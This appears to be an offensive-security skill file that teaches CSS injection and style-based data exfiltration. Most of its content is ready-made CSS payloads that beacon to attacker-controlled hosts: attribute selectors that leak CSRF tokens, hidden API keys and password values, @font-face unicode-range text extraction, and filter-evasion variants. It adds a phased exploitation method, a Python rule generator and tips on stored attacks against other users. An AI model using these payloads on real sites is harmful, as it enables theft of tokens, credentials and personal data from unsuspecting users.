---
name: css-injection-exfiltration
aliases: ["css-injection-exfiltration"]
category: vulnerabilities
description: CSS injection and style-based data exfiltration — attribute selector exfil, @font-face Unicode range enumeration, CSS variable injection, and blind CSS data extraction
depends_on: []
---

# CSS Injection & Style-Based Exfiltration

When user-controlled CSS is injected into a page, scripts aren't needed to steal data. CSS selectors can match content character-by-character and beacon matches to an attacker-controlled server via `background-image` URLs. This works even with the strictest Content-Security-Policy that blocks ALL scripts.

## Why CSS Injection Is Overlooked

Security testing focuses on `<script>` execution, but CSS injection is:
- **Undetectable by CSP** — `style-src` often allows inline styles
- **Silent** — no script execution, no console errors, no alert boxes
- **Persistent** — stored CSS fires on every page load
- **Cross-page** — injected in one page, exfiltrates data from another (via cached stylesheets)
- **Defense-blind** — most WAFs, sanitizers, and security scanners ignore CSS

## Attack Surface

### Direct CSS Injection Points

- User profile customization (bio, display name, status, custom CSS fields)
- Theme/color pickers that accept hex colors
- Markdown renderers that allow inline CSS or `<style>` blocks
- Rich text editors with HTML mode
- Email templates with user-controlled styles
- PDF/export templates with custom CSS
- Widget/embed customization panels
- Custom error pages with user input reflected in style attributes
- `style` attribute injection in HTML elements

### Injection Contexts

| Context | Injection | Impact |
|---------|-----------|--------|
| `<style>` block | Full CSS rules | Maximum exfiltration |
| `style=""` attribute | Property:value pairs | Limited but usable |
| `<link>` href | URL to external stylesheet | Full control via hosted CSS |
| CSS custom properties | `--user-input: value` | Context-dependent |
| `@import` URL | URL inside CSS | Remote stylesheet inclusion |

## Exfiltration Primitives

### Attribute Selector Exfiltration

Match input values character-by-character:

```css
/* Exfiltrate CSRF token — starts with 'a'? */
input[name="csrf_token"][value^="a"] {
    background-image: url('https://attacker.com/exfil?token_starts_with=a');
}
/* Starts with 'b'? */
input[name="csrf_token"][value^="b"] {
    background-image: url('https://attacker.com/exfil?token_starts_with=b');
}
/* ... through 'z', 'A'-'Z', '0'-'9' */
```

**Full character set exfiltration**:
```css
/* Position 1 */
input[name="csrf_token"][value^="0"] { background: url(//x.com/0); }
input[name="csrf_token"][value^="1"] { background: url(//x.com/1); }
/* ... all 36 alphanumeric + special chars */

/* Position 2 (requires knowing position 1) */
input[name="csrf_token"][value^="a0"] { background: url(//x.com/a0); }
input[name="csrf_token"][value^="a1"] { background: url(//x.com/a1); }
/* ... */
```

The browser loads the matching `background-image` URL → your server logs which prefix matched → you extract the value one character at a time.

### Advanced Attribute Selectors

CSS attribute selectors support more than just `^=`:

| Selector | Meaning | Use |
|----------|---------|-----|
| `[value^="X"]` | Starts with X | Character-by-character extraction |
| `[value$="X"]` | Ends with X | Suffix extraction |
| `[value*="X"]` | Contains X | Presence/absence detection |
| `[value~="X"]` | Contains word X | Space-separated list matching |
| `[value\|="X"]` | Starts with X followed by `-` | Language code extraction |

**Password field extraction**:
```css
/* Does the password contain 'password'? */
input[type="password"][value*="password"] {
    background-image: url('//attacker.com/found_password');
}
```

**Hidden field extraction**:
```css
input[type="hidden"][name="api_key"][value^="a"] { ... }
```

### @font-face Unicode Range Exfiltration

Extract text content using font loading detection:

```css
@font-face {
    font-family: exfil;
    src: url('//attacker.com/char_a'), local('Arial');
    unicode-range: U+0061; /* 'a' */
}
@font-face {
    font-family: exfil;
    src: url('//attacker.com/char_b'), local('Arial');
    unicode-range: U+0062; /* 'b' */
}

/* Apply to target element */
.secret-content {
    font-family: exfil;
}
```

When the browser renders text containing 'a', it loads the font from `attacker.com/char_a`. The attacker knows the page contains 'a'. Iterate through Unicode ranges to extract full text.

### CSS Custom Property (Variable) Injection

When CSS variables are user-controlled:
```css
/* Injected: --user-theme-color: red */
/* But what if we inject a URL? */

--user-bg: url('//attacker.com/exfil?data=stolen');
body { background-image: var(--user-bg); }
```

### scroll-to-text-fragment Exfiltration

Combined with CSS:
```css
:target::before {
    content: url('//attacker.com/scroll_target_hit');
}
/* Navigate to #secret-element → hits :target → beacons */
```

### Ligature-Based Exfiltration

Create custom font with ligatures that map words to single glyphs with known metrics:
```css
@font-face {
    font-family: exfil;
    src: url('//attacker.com/secret_a_b_c.woff');
}
.secret-text {
    font-family: exfil;
    /* If text is "abc", browser loads the font → attacker knows text contained "abc" */
}
```

## Blind CSS Injection

When you can't see the page but CSS is injected:

### Timing-Based Detection

```css
/* If the element exists, the animation runs, and timing changes */
* { animation: exfil 0.1s; }
@keyframes exfil {
    from { background: url('//attacker.com/element_exists'); }
    to { background: url('//attacker.com/animation_ran'); }
}
```

### Conditional Imports

```css
@import url('//attacker.com/css_injection_confirmed');
/* If the page loads this, the import fires → CSS injection confirmed */
```

## Cross-Page and Persistent Attacks

### Stylesheet Cache Poisoning

If CSS is stored and served to other users:
```css
/* Injected in your profile bio → served to anyone viewing your profile */
input[name="csrf_token"][value^="a"] {
    background-image: url('//attacker.com/victim_csrf_a');
}
/* Extract OTHER users' CSRF tokens when they view your profile */
```

### Import Chain Poisoning

```css
@import url('/api/users/search?q=test');
/* If search results contain user-controlled content with CSS injection,
   the imported page's CSS runs in the context of the importing page */
```

## Defense Evasion

### When `url()` is filtered:
```css
/* Try alternate URL functions */
background: image-set(url('//x.com') 1x);
cursor: url('//x.com'), auto;
list-style-image: url('//x.com');
border-image-source: url('//x.com');
```

### When `http://` is blocked:
```css
background-image: url('//attacker.com/exfil');     /* Protocol-relative */
background-image: url('https://attacker.com/exfil'); /* HTTPS */
background-image: url('data:image/png;base64,...');  /* Inline — no exfil, but bypass test */
```

### When backslashes/dots blocked:
```css
background-image: url(//attacker\x2ecom/exfil);    /* Hex-encoded dot */
background-image: url(//attacker%2ecom/exfil);      /* URL-encoded */
```

### CSS Minification Bypass

If injected CSS is minified/broken by backend:
```css
/* Use compact selectors without spaces */
input[value^="a"]{background:url(//x.com/a)}
*[name="token"][value^="b"]{background:url(//x.com/b)}
```

## Testing Methodology

### Phase 1: Injection Confirmation

1. Inject a simple canary: `body { background-color: red !important; }`
2. If the page turns red → CSS injection confirmed
3. If no visible change → test with `background-image: url('//your-server/canary')` and watch for HTTP request

### Phase 2: Context Assessment

- Is injection in a `<style>` block or `style=""` attribute?
- Is the injected CSS served to other users? (stored)
- What CSP is in place? (check `style-src` directive)
- Are there `input[type="hidden"]` fields with secrets?

### Phase 3: Target Selection

Prioritize extraction targets:
1. CSRF tokens (in hidden inputs)
2. API keys (in hidden inputs or JS variables — harder via CSS)
3. PII in visible text (via @font-face Unicode range)
4. Session tokens in URL parameters
5. Page content (admin panel data, user lists)

### Phase 4: Exfiltration

1. Craft attribute selectors for hidden input values
2. Deploy @font-face for visible text extraction
3. Monitor your server for incoming HTTP requests
4. Reconstruct extracted data from request logs

### Phase 5: Automation

CSS injection exfiltration is tedious manually. Use tooling:
```python
# Generate CSS rules for all alphanumeric characters at each position
chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'
for i, c in enumerate(chars):
    print(f'input[value^="{c}"] {{ background: url(//x.com/{i}); }}')
```

## Validation

- **Injection confirmed**: Browser loaded attacker's external resource via CSS
- **Data extracted**: At least one character of a secret value exfiltrated
- **No script required**: CSP allows no scripts, CSS bypass works
- **Cross-user impact** (if stored): Other user's data extracted

## Impact

- CSRF token exfiltration → full CSRF bypass
- API key / secret exfiltration
- PII extraction from protected pages
- Admin panel data extraction (user lists, email addresses)
- Session identifier extraction from URL parameters
- Full page content reconstruction via Unicode range scanning

## Pro Tips

1. CSS injection is the JavaScript-blocked attacker's best friend — always test after confirming script injection is blocked
2. One injected CSS rule with a broad selector can extract from EVERY matching element on the page
3. Stored CSS injection is dramatically more valuable than reflected — it fires for every victim
4. Attribute selectors are case-sensitive by default; add `i` flag: `[value^="a" i]` for case-insensitive matching
5. CSS injection in `<style>` is ~100x more powerful than in `style=""` attribute
6. CSP's `style-src 'unsafe-inline'` is the default in most apps — CSS injection works everywhere
7. For @font-face exfiltration, Chrome loads fonts lazily — force rendering by applying to visible text
8. CSS exfiltration speed: ~1 character per second via sequential injection, ~all-at-once via pre-built ruleset
